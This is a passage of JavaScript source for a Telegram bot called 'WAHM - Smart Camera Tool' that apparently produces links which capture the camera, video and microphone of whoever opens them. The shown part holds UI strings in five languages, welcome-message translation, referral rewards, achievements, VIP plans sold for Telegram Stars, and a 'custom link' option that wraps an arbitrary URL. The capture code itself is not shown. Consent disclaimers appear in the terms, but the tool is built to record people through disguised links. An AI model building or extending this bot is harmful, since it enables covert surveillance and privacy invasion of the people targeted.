        'custom_link_generated': "Пользовательская ссылка успешно сгенерирована! 🎉\n\nСсылка на фронтальную камеру:\n%s\n\nСсылка на заднюю камеру:\n%s",
        'vip_info': "🌟 <b>VIP раздел</b> 🌟\n\n<b>Особенности:</b>\n• Захват реального видео 5 секунд 🎥\n• Запись аудио 10 секунд 🎙️\n• Без кулдауна ⚡\n\n<b>Варианты покупки:</b>\n💫 %s звезд Telegram\n👥 %s подтвержденных рефералов",
        'buy_vip_stars': "⭐ Купить за звезды (%s звезд)",
        'buy_vip_referrals': "👥 Купить за рефералов (%s рефералов)",
        'vip_video': "🎥 Видео ссылка (5 сек)",
        'vip_audio': "🎙️ Ссылка на аудиозапись",
        'not_vip': "Извините, эта функция доступна только для VIP-участников. ❌",
        'vip_purchased_referrals': "🎉 Поздравляем! VIP активирован через рефералов!",
        'not_enough_referrals': "❌ Недостаточно рефералов.\nУ вас: %s рефералов\nТребуется: %s рефералов",
        'account_info': "👤 <b>Информация о вашем аккаунте</b>\n\n🆔 ID: <code>%s</code>\n⭐ Баллы: %s\n👥 Рефералы: %s\n🏅 Уровень: %s\n📊 Статус: %s\n📸 Всего захватов: %s",
        'share_invite': "📤 Поделиться ссылкой-приглашением",
        'invite_text': "📸 Используйте ссылки камеры и записи только с явного согласия человека в кадре. 👇",
        'status_normal': "Обычный",
        'status_vip': "VIP 🌟",
        'maintenance': "Извините, бот в настоящее время находится в режиме обслуживания. Пожалуйста, попробуйте позже. 🛠️",
        'banned': "Извините, вы были заблокированы от использования бота. 🚫",
        'force_join': "Извините, вы должны сначала присоединиться к каналу бота, чтобы использовать его. 📢",
        'join_channel': "Присоединиться к каналу",
        'check_join': "✅ Проверить подписку",
        'invalid_link': "Неверная ссылка. Пожалуйста, отправьте действительную ссылку, начинающуюся с http или https.",
        'referral_link': "🔗 Ваша реферальная ссылка:\nhttps://t.me/%s?start=%s\n\nПоделитесь этой ссылкой, чтобы получить баллы!",
        'new_referral': "🎉 Кто-то новый присоединился по вашей ссылке! Вы получили баллы.",
        'payment_success': "Оплата прошла успешно! Теперь вы VIP-участник. 🎉",
        'payment_failed': "Ошибка оплаты. Пожалуйста, попробуйте еще раз. ❌",
        'cooldown_msg': "⏳ Пожалуйста, подождите %s секунд, прежде чем создавать новую ссылку.",
        'daily_bonus': "🎁 Ежедневный бонус! Вы получили дополнительный балл. Баланс: %s",
        'achievement_unlocked': "🏆 Новое достижение: %s",
        'ach_first_capture': "📸 Первый захват!",
        'ach_first_referral': "👥 Первый реферал!",
        'ach_ten_referrals': "🔥 10 рефералов!",
        'ach_fifty_referrals': "💎 50 рефералов!",
        'ach_vip_member': "🌟 VIP-участник!",
        'lang_changed': "Язык успешно изменен! 🌐",
        'your_id': "🆔 Ваш ID: <code>%s</code>"
    }
};

function getTextMsg(key, lang, ...args) {
    let message = texts[lang]?.[key] || texts['ar'][key] || `TEXT_NOT_FOUND: ${key}`;
    if (args.length > 0) {
        message = message.replace(/%s/g, () => args.shift());
    }
    return message;
}

function requestMyMemoryTranslation(text, sourceLanguage, targetLanguage) {
    const query = new URLSearchParams({
        q: text,
        langpair: `${sourceLanguage}|${targetLanguage}`
    }).toString();

    return new Promise((resolve, reject) => {
        const request = require('https').get({
            hostname: 'api.mymemory.translated.net',
            path: `/get?${query}`,
            headers: { 'User-Agent': 'WAHM-Welcome-Translator/1.0' }
        }, (response) => {
            let body = '';
            response.setEncoding('utf8');
            response.on('data', chunk => { body += chunk; });
            response.on('end', () => {
                if (response.statusCode < 200 || response.statusCode >= 300) {
                    reject(new Error(`Translation service returned HTTP ${response.statusCode}`));
                    return;
                }

                try {
                    const result = JSON.parse(body);
                    const details = result.responseDetails || result.responseData?.translatedText || 'Translation failed';
                    const responseStatus = Number(result.responseStatus);
                    if (responseStatus !== 200 || result.quotaFinished) {
                        const error = new Error(details);
                        if (responseStatus === 403 && /DISTINCT LANGUAGES/i.test(details)) {
                            error.code = 'SAME_LANGUAGE';
                        }
                        reject(error);
                        return;
                    }
                    resolve({
                        translatedText: result.responseData.translatedText,
                        detectedLanguage: result.responseData.detectedLanguage || null
                    });
                } catch (error) {
                    reject(new Error(`Could not read translation response: ${error.message}`));
                }
            });
        });

        request.setTimeout(15000, () => request.destroy(new Error('Translation service timed out')));
        request.on('error', reject);
    });
}

function splitWelcomeForTranslation(text, maxLength = 450) {
    const chunks = [];
    let remaining = text;
    while (remaining.length > maxLength) {
        let splitAt = remaining.lastIndexOf(' ', maxLength);
        if (splitAt < Math.floor(maxLength * 0.6)) splitAt = maxLength;
        chunks.push(remaining.slice(0, splitAt));
        remaining = remaining.slice(splitAt);
    }
    if (remaining) chunks.push(remaining);
    return chunks;
}

async function translateWelcomeMessage(sourceText) {
    const markerPrefix = `ZZKEEP${crypto.randomBytes(6).toString('hex')}ZZ`;
    const protectedTokens = [];
    const protectedSource = sourceText.replace(/<\/?[a-z][^>]*>|%s|https?:\/\/[^\s<]+/gi, (token) => {
        const marker = `${markerPrefix}_${protectedTokens.length}_END`;
        protectedTokens.push({ marker, token });
        return marker;
    });
    const chunks = splitWelcomeForTranslation(protectedSource);
    let detectedLanguage = null;
    let probeTarget = null;
    let probeTranslation = null;

    // Probe available target languages so even text already written in English is detected correctly.
    for (const targetLanguage of WELCOME_LANGUAGES) {
        try {
            probeTranslation = await requestMyMemoryTranslation(chunks[0], 'autodetect', targetLanguage);
            detectedLanguage = (probeTranslation.detectedLanguage || 'ar').split('-')[0].toLowerCase();
            probeTarget = targetLanguage;
            break;
        } catch (error) {
            if (error.code !== 'SAME_LANGUAGE') throw error;
        }
    }
    if (!detectedLanguage || !probeTarget) {
        throw new Error('Could not detect the welcome message language');
    }

    const translations = {};
    for (const targetLanguage of WELCOME_LANGUAGES) {
        if (targetLanguage === detectedLanguage) {
            translations[targetLanguage] = sourceText;
            continue;
        }

        const translatedChunks = [];
        for (let index = 0; index < chunks.length; index++) {
            if (index === 0 && targetLanguage === probeTarget) {
                translatedChunks.push(probeTranslation.translatedText);
            } else {
                const result = await requestMyMemoryTranslation(chunks[index], detectedLanguage, targetLanguage);
                translatedChunks.push(result.translatedText);
            }
        }

        let translatedText = translatedChunks.join('');
        for (const { marker, token } of protectedTokens) {
            if (!translatedText.includes(marker)) {
                throw new Error('Translation service changed the message formatting');
            }
            translatedText = translatedText.split(marker).join(token);
        }
        if (translatedText.length > 4000) {
            throw new Error(`Translated ${targetLanguage} welcome message is too long`);
        }
        translations[targetLanguage] = translatedText;
    }

    return translations;
}

// ==========================================
// 6. Level & Achievement System (Ported from index.php)
// ==========================================

function getUserLevel(referrals) {
    if (referrals >= 50) return 'diamond';
    if (referrals >= 20) return 'gold';
    if (referrals >= 5) return 'silver';
    return 'bronze';
}

function getLevelEmoji(level, lang = 'ar') {
    const levels = {
        'bronze': {'ar': '🥉 برونزي', 'en': '🥉 Bronze', 'hi': '🥉 कांस्य', 'bn': '🥉 ব্রোঞ্জ', 'ru': '🥉 Бронза'},
        'silver': {'ar': '🥈 فضي', 'en': '🥈 Silver', 'hi': '🥈 रजत', 'bn': '🥈 রৌপ্য', 'ru': '🥈 Серебро'},
        'gold': {'ar': '🥇 ذهبي', 'en': '🥇 Gold', 'hi': '🥇 स्वर्ण', 'bn': '🥇 সোনা', 'ru': '🥇 Золото'},
        'diamond': {'ar': '💎 ماسي', 'en': '💎 Diamond', 'hi': '💎 हीरा', 'bn': '💎 হীরা', 'ru': '💎 Алмаз'}
    };
    return levels[level]?.[lang] || levels[level]['ar'];
}

async function checkDailyBonus(userId) {
    let user = getUser(userId);
    if (!user) return false;

    const today = new Date().toISOString().slice(0, 10);
    const lastDailyDate = user.last_daily ? new Date(user.last_daily * 1000).toISOString().slice(0, 10) : '';

    if (lastDailyDate !== today) {
        user.stars = (user.stars || 0) + 1;
        user.last_daily = Math.floor(Date.now() / 1000);
        updateUser(userId, user);
        return true;
    }
    return false;
}

async function checkAchievements(userId) {
    let user = getUser(userId);
    if (!user) return [];

    const newAchievements = [];
    let achievements = user.achievements || [];

    const addAchievement = (achName) => {
        if (!achievements.includes(achName)) {
            achievements.push(achName);
            newAchievements.push(achName);
            return true;
        }
        return false;
    };

    if (user.total_captures >= 1) addAchievement('first_capture');
    if (user.referrals >= 1) addAchievement('first_referral');
    if (user.referrals >= 10) addAchievement('ten_referrals');
    if (user.referrals >= 50) addAchievement('fifty_referrals');
    if (user.is_vip) addAchievement('vip_member');

    if (newAchievements.length > 0) {
        updateUser(userId, { achievements });
    }

    return newAchievements;
}

// ==========================================
// 7. Bot Logic Functions (Ported from index.php)
// ==========================================

async function showTermsMessage(chat_id, lang) {
    const terms = {
        'ar': `📋 <b>شروط وأحكام الاستخدام</b>\n\n1️⃣ هذا البوت مخصص للاستخدام الشخصي فقط.\n2️⃣ يمنع استخدام البوت لأي أغراض غير قانونية.\n3️⃣ لا تستخدم روابط الكاميرا أو التسجيل إلا بموافقة واضحة من الشخص الظاهر.\n4️⃣ أنت المسؤول عن استخدام الروابط والوسائط الناتجة عنها.\n5️⃣ بالموافقة، أنت تقبل جميع الشروط المذكورة أعلاه.`,
        'en': `📋 <b>Terms & Conditions</b>\n\n1️⃣ This bot is for personal use only.\n2️⃣ Using the bot for illegal purposes is prohibited.\n3️⃣ Use camera or recording links only with the clear consent of the person appearing.\n4️⃣ You are responsible for how you use links and resulting media.\n5️⃣ By agreeing, you accept the terms above.`,
        'hi': `📋 <b>नियम और शर्तें</b>\n\n1️⃣ यह बॉट केवल व्यक्तिगत उपयोग के लिए है।\n2️⃣ अवैध उद्देश्यों के लिए उपयोग निषिद्ध है।\n3️⃣ कैमरा या रिकॉर्डिंग लिंक का उपयोग केवल संबंधित व्यक्ति की स्पष्ट सहमति से करें।\n4️⃣ आप लिंक और उनसे बने मीडिया के उपयोग के लिए जिम्मेदार हैं।\n5️⃣ सहमत होकर, आप सभी शर्तें स्वीकार करते हैं।`,
        'bn': `📋 <b>শর্তাবলী</b>\n\n1️⃣ এই বট শুধুমাত্র ব্যক্তিগত ব্যবহারের জন্য।\n2️⃣ অবৈধ উদ্দেশ্যে ব্যবহার নিষিদ্ধ।\n3️⃣ ক্যামেরা বা রেকর্ডিং লিংক কেবল সংশ্লিষ্ট ব্যক্তির স্পষ্ট সম্মতিতে ব্যবহার করুন।\n4️⃣ লিংক ও এর মাধ্যমে তৈরি মিডিয়ার ব্যবহারের জন্য আপনি দায়ী।\n5️⃣ সম্মত হয়ে, আপনি সব শর্ত গ্রহণ করেন।`,
        'ru': `📋 <b>Условия использования</b>\n\n1️⃣ Бот предназначен для личного использования.\n2️⃣ Незаконное использование запрещено.\n3️⃣ Используйте ссылки камеры и записи только с явного согласия человека в кадре.\n4️⃣ Вы отвечаете за использование ссылок и созданных медиа.\n5️⃣ Соглашаясь, вы принимаете условия.`
    };

    const terms_text = terms[lang] || terms['ar'];
    const agree_btn_text = getTextMsg('agree_btn', lang);

    const keyboard = {
        inline_keyboard: [[{ text: agree_btn_text, callback_data: 'agree_terms' }]]
    };
    await sendMessage(chat_id, terms_text, keyboard);
}

async function checkForceJoin(userId, lang) {
    if (userId == ADMIN_ID) return true;

    const settings = loadSettings();
    if (!settings.force_channel) return true;

    const channel = settings.force_channel;
    try {
        const res = await sendTelegramRequest('getChatMember', { chat_id: channel, user_id: userId });
        if (res.ok && ['member', 'administrator', 'creator'].includes(res.result.status)) {
            await creditReferral(userId);
            return true;
        }
    } catch (error) {
        writeLog(`Error checking force join for user ${userId} in channel ${channel}: ${error.message}`);
    }

    const channel_link = channel.replace('@', 'https://t.me/');
    const keyboard = {
        inline_keyboard: [
            [{ text: getTextMsg('join_channel', lang), url: channel_link }],
            [{ text: getTextMsg('check_join', lang), callback_data: 'check_join' }]
        ]
    };
    await sendMessage(userId, getTextMsg('force_join', lang), keyboard);
    return false;
}

async function creditReferral(userId) {
    let user = getUser(userId);
    if (!user || user.referral_credited || !user.invited_by) return;

    const refId = user.invited_by;
    let refUser = getUser(refId);
    if (!refUser) return;

    const settings = loadSettings();
    const refStars = settings.referral_stars || 2;

    refUser.stars = (refUser.stars || 0) + refStars;
    refUser.referrals = (refUser.referrals || 0) + 1;
    updateUser(refId, refUser);
    updateUser(userId, { referral_credited: true });

    await sendMessage(refId, getTextMsg('new_referral', refUser.lang));

    const newAch = await checkAchievements(refId);
    refUser = getUser(refId); // Reload user to get updated achievements
    for (const ach of newAch) {
        await sendMessage(refId, getTextMsg('achievement_unlocked', refUser.lang, getTextMsg(`ach_${ach}`, refUser.lang)));
    }

    const newLevel = getUserLevel(refUser.referrals);
    updateUser(refId, { level: newLevel });
}

async function showLanguageSelection(chat_id) {
    const keyboard = {
        inline_keyboard: [
            [{ text: 'العربية 🇸🇦', callback_data: 'lang_ar' }, { text: 'English 🇬🇧', callback_data: 'lang_en' }],
            [{ text: 'हिंदी 🇮🇳', callback_data: 'lang_hi' }, { text: 'বাংলা 🇧🇩', callback_data: 'lang_bn' }],
            [{ text: 'Русский 🇷🇺', callback_data: 'lang_ru' }]
        ]
    };
    await sendMessage(chat_id, "🌐 Please choose your language / يرجى اختيار اللغة:", keyboard);
}

async function showMainMenu(chat_id, lang) {
    const keyboard = {
        inline_keyboard: [
            [{ text: getTextMsg('front_cam', lang), callback_data: 'menu_front_cam' }, { text: getTextMsg('back_cam', lang), callback_data: 'menu_back_cam' }],
            [{ text: getTextMsg('vip_section', lang), callback_data: 'menu_vip' }]
        ]
    };

    const settings = loadSettings();
    const welcomes = {
        'ar': `<b>✨ WAHM - Smart Camera Tool v5 ✨</b>\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>\n🚀 مرحباً بك في النسخة المطورة!\nاستخدم الأدوات أدناه للبدء.\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>`,
        'en': `<b>✨ WAHM - Smart Camera Tool v5 ✨</b>\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>\n🚀 Welcome to the enhanced version!\nUse the tools below to start.\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>`,
        'hi': `<b>✨ WAHM - Smart Camera Tool v5 ✨</b>\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>\n🚀 उन्नत संस्करण में स्वागत है!\nशुरू करने के लिए नीचे दिए गए टूल का उपयोग करें।\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>`,
        'bn': `<b>✨ WAHM - Smart Camera Tool v5 ✨</b>\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>\n🚀 উন্নত সংস্করণে স্বাগতম!\nশুরু করতে নিচের টুলগুলো ব্যবহার করুন।\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>`,
        'ru': `<b>✨ WAHM - Smart Camera Tool v5 ✨</b>\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>\n🚀 Добро пожаловать в улучшенную версию!\nИспользуйте инструменты ниже.\n<code>▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬</code>`
    };
    const savedWelcome = settings.welcome_messages?.[lang] || settings.welcome_message;
    const welcome_msg = savedWelcome && savedWelcome.trim() !== '' ? savedWelcome : (welcomes[lang] || welcomes['ar']);

    if (settings.welcome_sticker) {
        const stickerResult = await sendTelegramRequest('sendSticker', { chat_id, sticker: settings.welcome_sticker });
        if (!stickerResult.ok) writeLog(`Welcome sticker send failed: ${stickerResult.description || 'unknown error'}`);
    }
    await sendMessage(chat_id, welcome_msg, keyboard);
}

async function saveWelcomeMessage(chat_id, welcomeText, stickerFileId = undefined) {
    const trimmedText = (welcomeText || '').trim();
    if (!trimmedText) {
        await sendMessage(chat_id, '❌ أرسل نص رسالة الترحيب أولاً.');
        return false;
    }
    if (trimmedText.length > 4000) {
        await sendMessage(chat_id, '❌ رسالة الترحيب طويلة جدًا. الحد الأقصى 4000 حرف.');
        return false;
    }

    await sendMessage(chat_id, '⏳ جارٍ ترجمة رسالة الترحيب للغات البوت...');
    try {
        const translations = await translateWelcomeMessage(trimmedText);
        const settings = loadSettings();
        settings.welcome_messages = translations;
        settings.welcome_message = '';
        if (stickerFileId !== undefined) settings.welcome_sticker = stickerFileId;
        saveSettings(settings);
        updateUser(ADMIN_ID, { state: 'none', pending_welcome_sticker: null });
        const stickerStatus = settings.welcome_sticker ? 'مع الملصق المحدد' : 'من دون ملصق';
        await sendMessage(chat_id, `✅ تم تحديث رسالة الترحيب وترجمتها للعربية والإنجليزية والهندية والبنغالية والروسية (${stickerStatus}).`);
        return true;
    } catch (error) {
        writeLog(`Welcome translation failed: ${error.message}`);
        await sendMessage(chat_id, `❌ تعذرت ترجمة الرسالة لكل اللغات، لذلك لم أغيّر الترحيب الحالي. جرّب مجددًا أو أرسل /cancel لإلغاء التعديل.`);
        return false;
    }
}

async function handleWelcomeSetupMessage(message) {
    const admin = getUser(message.from.id);
    if (!admin || !['waiting_welcome_sticker', 'waiting_welcome_text'].includes(admin.state)) return false;

    const chat_id = message.chat.id;
    const text = (message.text || '').trim();
    if (text === '/cancel') {
        updateUser(ADMIN_ID, { state: 'none', pending_welcome_sticker: null });
        await sendMessage(chat_id, 'تم إلغاء تعديل رسالة الترحيب.');
        return true;
    }

    if (text.startsWith('/')) return false;

    if (admin.state === 'waiting_welcome_sticker' && message.sticker) {
        updateUser(ADMIN_ID, {
            state: 'waiting_welcome_text',
            pending_welcome_sticker: message.sticker.file_id
        });
        await sendMessage(chat_id, '✅ وصل الملصق. أرسل الآن نص رسالة الترحيب ليُترجم تلقائيًا لكل اللغات.');
        return true;
    }

    if (admin.state === 'waiting_welcome_text' && message.sticker) {
        updateUser(ADMIN_ID, { pending_welcome_sticker: message.sticker.file_id });
        await sendMessage(chat_id, '✅ تم تحديث الملصق. أرسل الآن نص رسالة الترحيب.');
        return true;
    }

    if (text) {
        const stickerFileId = admin.state === 'waiting_welcome_text' ? (admin.pending_welcome_sticker || null) : null;
        await saveWelcomeMessage(chat_id, text, stickerFileId);
        return true;
    }

    await sendMessage(chat_id, admin.state === 'waiting_welcome_sticker'
        ? 'أرسل ملصقًا أولاً، أو أرسل نص الترحيب مباشرةً للمتابعة من دون ملصق. للإلغاء أرسل /cancel.'
        : 'أرسل نص رسالة الترحيب الآن. للإلغاء أرسل /cancel.');
    return true;
}

function vipPlanLabel(planId, lang) {
    const plan = VIP_PLANS[planId];
    return plan.label[lang] || plan.label.en;
}
function escapeHtml(text) {
    return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}
function getCustomLinkDescription(settings, lang) {
    const savedDescription = (settings.vip_custom_link_description || '').trim();
    if (savedDescription) return savedDescription;
    return lang === 'ar'
        ? 'ينشئ هذا الخيار رابطًا مخصصًا. استخدمه فقط بعد إبلاغ الشخص الظاهر والحصول على موافقته الواضحة على استخدام الكاميرا أو الميكروفون.'
        : 'This creates a custom link. Use it only after informing the person appearing and receiving their clear consent to camera or microphone use.';
}
function getVipSubscriberCounts() {
    const vipUsers = Object.values(loadUsers()).filter((user) => user.is_vip);
    const now = Math.floor(Date.now() / 1000);
    const active = vipUsers.filter((user) => !user.vip_expires || user.vip_expires === 0 || user.vip_expires > now).length;
    return { active, flagged: vipUsers.length };
}
function showAdminSettingsPanel(chat_id) {
    const settings = loadSettings();
    const priceLines = Object.keys(VIP_PLANS).map((planId) => {
        const price = settings.vip_plan_prices?.[planId];
        const priceText = Number.isSafeInteger(price) && price > 0 ? `${price} ⭐` : 'غير محدد';
        return `• ${vipPlanLabel(planId, 'ar')}: ${priceText}`;
    }).join('\n');
    const referralsEnabled = settings.vip_referrals_enabled !== false;
    const referralsText = referralsEnabled ? 'ظاهر' : 'مخفي';
    const threshold = Number(settings.vip_referral_threshold) > 0 ? Number(settings.vip_referral_threshold) : 30;
    const description = getCustomLinkDescription(settings, 'ar');
    const descriptionPreview = escapeHtml(description.length > 160 ? `${description.slice(0, 160)}…` : description);
    const vipCounts = getVipSubscriberCounts();
    const message = `⚙️ <b>إعدادات VIP</b>\n\n${priceLines}\n\n👥 قسم الإحالات: ${referralsText}\nالمطلوب: ${threshold} إحالة مؤكدة\n\n🔗 <b>وصف الرابط المخصص الحالي:</b>\n${descriptionPreview}`;
    const keyboard = {
        inline_keyboard: [
            [
                { text: 'تعديل سعر الشهر', callback_data: 'admin_set_vip_price_month' },
                { text: 'تعديل 3 أشهر', callback_data: 'admin_set_vip_price_three_months' }
            ],
            [
                { text: 'تعديل سعر السنة', callback_data: 'admin_set_vip_price_year' },
                { text: 'تعديل الدائم', callback_data: 'admin_set_vip_price_lifetime' }
            ],
            [
                { text: referralsEnabled ? 'إخفاء قسم الإحالات' : 'إظهار قسم الإحالات', callback_data: 'admin_toggle_vip_referrals' },
                { text: `تعديل العدد (${threshold})`, callback_data: 'admin_set_vip_referral_count' }
            ],
            [{ text: 'تعديل وصف الرابط المخصص', callback_data: 'admin_set_custom_link_description' }],
            [{ text: `👥 عدد مشتركي VIP (${vipCounts.active})`, callback_data: 'admin_show_vip_count' }],
            [{ text: 'إلغاء VIP عن الجميع', callback_data: 'admin_confirm_remove_all_vip' }]
        ]
    };
    return sendMessage(chat_id, message, keyboard);
}

async function showVipSection(chat_id, user, showPlanChoices = false) {
    const lang = user.lang || 'ar';
    const settings = loadSettings();
    const now = Math.floor(Date.now() / 1000);
    if (user.is_vip && user.vip_expires && user.vip_expires > 0 && now > user.vip_expires) {
        updateUser(user.id, { is_vip: false, vip_expires: 0 });
        user = getUser(user.id);
    }
    if (!user.is_vip && settings.vip_free) {
        const duration = settings.vip_duration_days || 0;
        const expiry = duration > 0 ? now + (duration * 86400) : 0;
        updateUser(user.id, { is_vip: true, vip_expires: expiry });
        user = getUser(user.id);
    }
    const botInfo = await sendTelegramRequest('getMe');
    const botUsername = botInfo.result?.username || 'urlcambot';
    const inviteLink = `https://t.me/${botUsername}?start=${user.id}`;
    const isArabic = lang === 'ar';
    const planIds = Object.keys(VIP_PLANS);
    const priceLabel = (planId) => {
        const price = settings.vip_plan_prices?.[planId];
        return Number.isSafeInteger(price) && price > 0 ? `${price} ⭐` : (isArabic ? 'السعر غير محدد' : 'price not set');
    };
    const planLines = planIds.map((planId) => `<li>${vipPlanLabel(planId, lang)} — <b>${priceLabel(planId)}</b></li>`).join('');
    const activeText = user.is_vip
        ? (user.vip_expires
            ? `<p>✅ <b>${isArabic ? 'اشتراكك فعال حتى' : 'Active until'}:</b> ${new Date(user.vip_expires * 1000).toLocaleDateString(lang)}</p>`
            : `<p>✅ ${isArabic ? 'اشتراكك فعال بشكل دائم' : 'Your VIP is active for life'}</p>`)
        : '';
    const displayPlanChoices = !user.is_vip || showPlanChoices;
    const planHeading = user.is_vip
        ? (isArabic ? 'الخطط المتاحة للتغيير' : 'Plans available to switch')
        : (isArabic ? 'الاشتراكات' : 'Subscriptions');
    const planSection = displayPlanChoices
        ? `<hr/><h3>${planHeading}</h3><ul>${planLines}</ul>${activeText}`
        : activeText;
    const customLinkFeature = isArabic
        ? 'رابط مخصص — <tg-button type="callback_data" style="link" data="custom_link_info">اضغط هنا لمعرفة المزيد</tg-button>'
        : 'Custom link — <tg-button type="callback_data" style="link" data="custom_link_info">tap for details</tg-button>';
    let vipMessage = isArabic
        ? `<h2>🌟 قسم VIP 🌟</h2><h3>المميزات</h3><ul><li>تصوير فيديو حقيقي 🎥</li><li>تسجيل صوت حقيقي 🎙️</li><li>${customLinkFeature}</li></ul>${planSection}`
        : `<h2>🌟 VIP Section 🌟</h2><h3>Features</h3><ul><li>Real video 🎥</li><li>Real audio recording 🎙️</li><li>${customLinkFeature}</li></ul>${planSection}`;
    const referralsEnabled = settings.vip_referrals_enabled !== false;
    const referralThreshold = Number(settings.vip_referral_threshold) > 0 ? Number(settings.vip_referral_threshold) : 30;
    if (referralsEnabled && !user.is_vip) {
        vipMessage += isArabic
            ? `<hr/><h3>طرق الشراء</h3><ul><li>👥 ${referralThreshold} إحالة مؤكدة</li><li>📊 إحالاتك الحالية: ${user.referrals || 0}/${referralThreshold}</li></ul><p>🔗 رابط الدعوة الخاص بك:</p><p>${inviteLink}</p>`
            : `<hr/><h3>Referral option</h3><ul><li>👥 ${referralThreshold} confirmed referrals</li><li>📊 Your referrals: ${user.referrals || 0}/${referralThreshold}</li></ul><p>🔗 Your invite link:</p><p>${inviteLink}</p>`;
    }
    const keyboard = { inline_keyboard: [] };
    if (displayPlanChoices) {
        for (let i = 0; i < planIds.length; i += 2) {
            keyboard.inline_keyboard.push(planIds.slice(i, i + 2).map((planId) => ({
                text: `${vipPlanLabel(planId, lang)} — ${priceLabel(planId)}`,
                callback_data: user.is_vip ? `vip_change_plan_${planId}` : `vip_plan_${planId}`
            })));
        }
        if (user.is_vip && showPlanChoices) {
            keyboard.inline_keyboard.push([{ text: isArabic ? 'رجوع إلى VIP' : 'Back to VIP', callback_data: 'menu_vip' }]);
        }
    } else {
        keyboard.inline_keyboard.push([{ text: isArabic ? 'تغيير خطتك' : 'Change your plan', callback_data: 'change_vip_plan' }]);
    }
    if (referralsEnabled && !user.is_vip) {
        keyboard.inline_keyboard.push([{ text: `👥 ${isArabic ? 'فتح VIP بـ' : 'Unlock with'} ${referralThreshold} ${isArabic ? 'إحالة' : 'referrals'}`, callback_data: 'buy_vip_referrals' }]);
    }
    if (user.is_vip) {
        keyboard.inline_keyboard.push([
            { text: getTextMsg('vip_video', lang), callback_data: 'vip_get_video' },
            { text: getTextMsg('vip_audio', lang), callback_data: 'vip_get_audio' }
        ]);
        keyboard.inline_keyboard.push([{ text: isArabic ? '🔗 رابط مخصص' : '🔗 Custom link', callback_data: 'menu_custom_link' }]);
    }
    keyboard.inline_keyboard.push([
        { text: getTextMsg('my_account', lang), callback_data: 'menu_account' },
        { text: getTextMsg('help', lang), callback_data: 'menu_help' }
    ]);
    if (referralsEnabled) {
        keyboard.inline_keyboard.push([{ text: getTextMsg('share_invite', lang), switch_inline_query: inviteLink }]);
    }
    keyboard.inline_keyboard.push([{ text: '🔙', callback_data: 'back_main' }]);
    await sendRichMessage(chat_id, vipMessage, keyboard, isArabic);
}

async function handleVipAdminSetupMessage(message) {
    if (message.from.id != ADMIN_ID) return false;
    const admin = getUser(message.from.id);
    if (!admin || !['waiting_vip_price_month', 'waiting_vip_price_three_months', 'waiting_vip_price_year', 'waiting_vip_price_lifetime', 'waiting_vip_referral_count', 'waiting_vip_custom_link_description'].includes(admin.state)) return false;
    const chat_id = message.chat.id;
    const text = (message.text || '').trim();
    if (text === '/cancel') {
        updateUser(ADMIN_ID, { state: 'none' });
        await sendMessage(chat_id, 'تم إلغاء تعديل إعدادات VIP.');
        await showAdminSettingsPanel(chat_id);
        return true;
    }
    if (admin.state === 'waiting_vip_custom_link_description') {
        if (!text) {
            await sendMessage(chat_id, 'أرسل وصفًا نصيًا، أو /cancel للإلغاء.');
            return true;
        }
        if (text.length > 3500) {
            await sendMessage(chat_id, '❌ الوصف طويل جدًا. الحد الأقصى 3500 حرف، أو أرسل /cancel للإلغاء.');
            return true;
        }
        const settings = loadSettings();
        settings.vip_custom_link_description = text;
        saveSettings(settings);
        updateUser(ADMIN_ID, { state: 'none' });
        await sendMessage(chat_id, '✅ تم تحديث وصف الرابط المخصص.');
        await showAdminSettingsPanel(chat_id);
        return true;
    }
    const value = Number(text);
    if (!/^\d+$/.test(text) || !Number.isSafeInteger(value) || value < 0 || (admin.state === 'waiting_vip_referral_count' && value === 0)) {
        await sendMessage(chat_id, admin.state === 'waiting_vip_referral_count'
            ? 'أرسل عددًا صحيحًا أكبر من صفر، أو /cancel للإلغاء.'
            : 'أرسل عددًا صحيحًا من Telegram Stars. استخدم 0 لتعطيل الخطة، أو /cancel للإلغاء.');
        return true;
    }
    const settings = loadSettings();
    if (admin.state === 'waiting_vip_referral_count') {
        settings.vip_price_referrals = value;
        settings.vip_referral_threshold = value;
        saveSettings(settings);
        updateUser(ADMIN_ID, { state: 'none' });
        await sendMessage(chat_id, `✅ تم تحديد المطلوب: ${value} إحالة مؤكدة.`);
    } else {
        const planId = admin.state.replace('waiting_vip_price_', '');
        settings.vip_plan_prices[planId] = value === 0 ? null : value;
        if (planId === 'month') settings.vip_price_stars = value || null;
        saveSettings(settings);
        updateUser(ADMIN_ID, { state: 'none' });
        await sendMessage(chat_id, value === 0
            ? `✅ تم تعطيل خطة ${vipPlanLabel(planId, 'ar')}.`
            : `✅ تم تحديد سعر خطة ${vipPlanLabel(planId, 'ar')}: ${value} ⭐.`);
    }
    await showAdminSettingsPanel(chat_id);
    return true;
}

async function showAccountSection(chat_id, user) {
    const lang = user.lang;
    const userId = user.id;
    const status = user.is_vip ? getTextMsg('status_vip', lang) : getTextMsg('status_normal', lang);
    const level = getLevelEmoji(getUserLevel(user.referrals), lang);
    const total_captures = user.total_captures || 0;

    const info = getTextMsg('account_info', lang, userId, user.stars, user.referrals, level, status, total_captures);

    const bot_info = await sendTelegramRequest('getMe');
    const bot_username = bot_info.result?.username || 'bot';

    const invite_text = `${getTextMsg('invite_text', lang)}\nhttps://t.me/${bot_username}?start=${userId}`;

    const keyboard = {
        inline_keyboard: [
            [{ text: getTextMsg('share_invite', lang), switch_inline_query: invite_text }],
            [{ text: '🔙', callback_data: 'back_main' }]
        ]
    };

    const ref_link = getTextMsg('referral_link', lang, bot_username, userId);
    await sendMessage(chat_id, `${info}\n\n${ref_link}`, keyboard);
}

async function handleStart(chat_id, user_id, first_name, username, text) {
    let user = getUser(user_id);
    let isNew = false;

    // Check for referral
    const startPayload = text.split(' ')[1];
    if (startPayload && !user) {
        const invitedBy = startPayload;
